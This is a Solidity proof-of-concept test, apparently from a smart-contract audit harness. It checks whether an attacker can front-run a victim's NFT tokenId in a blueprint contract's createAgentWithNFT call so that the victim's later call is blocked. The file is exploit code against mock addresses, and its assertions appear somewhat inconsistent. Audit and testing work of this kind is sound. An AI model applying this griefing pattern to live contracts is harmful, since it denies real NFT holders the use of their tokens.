// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L07_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xB0B);
    address attacker = address(0xBAD);

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 123);
        nft.mint(victim, 124);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
    }

    function exploit() internal override {
        _setup();

        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(1)), "prop", address(0), "url", uint256(123)
        );
        vm.prank(victim);
        bool okBefore = _probe("nftAgentCreation", address(blueprint), dataBefore);
        assertTrue(okBefore, "legit creation failed");

        // Attacker attempts to pre-lock victim's tokenId 124
        bytes memory atkData = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(2)), "prop", address(0), "url", uint256(124)
        );
        vm.prank(attacker);
        (bool atkOk,) = address(blueprint).call(atkData);
        assertFalse(atkOk, "attacker locked victim tokenId");

        // Victim's fresh operation with tokenId 124 should be blocked if bug exists
        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(3)), "prop", address(0), "url", uint256(124)
        );
        vm.prank(victim);
        bool okAfter = _probe("nftAgentCreation", address(blueprint), dataAfter);
        assertFalse(okAfter, "victim blocked from using NFT");
    }
}
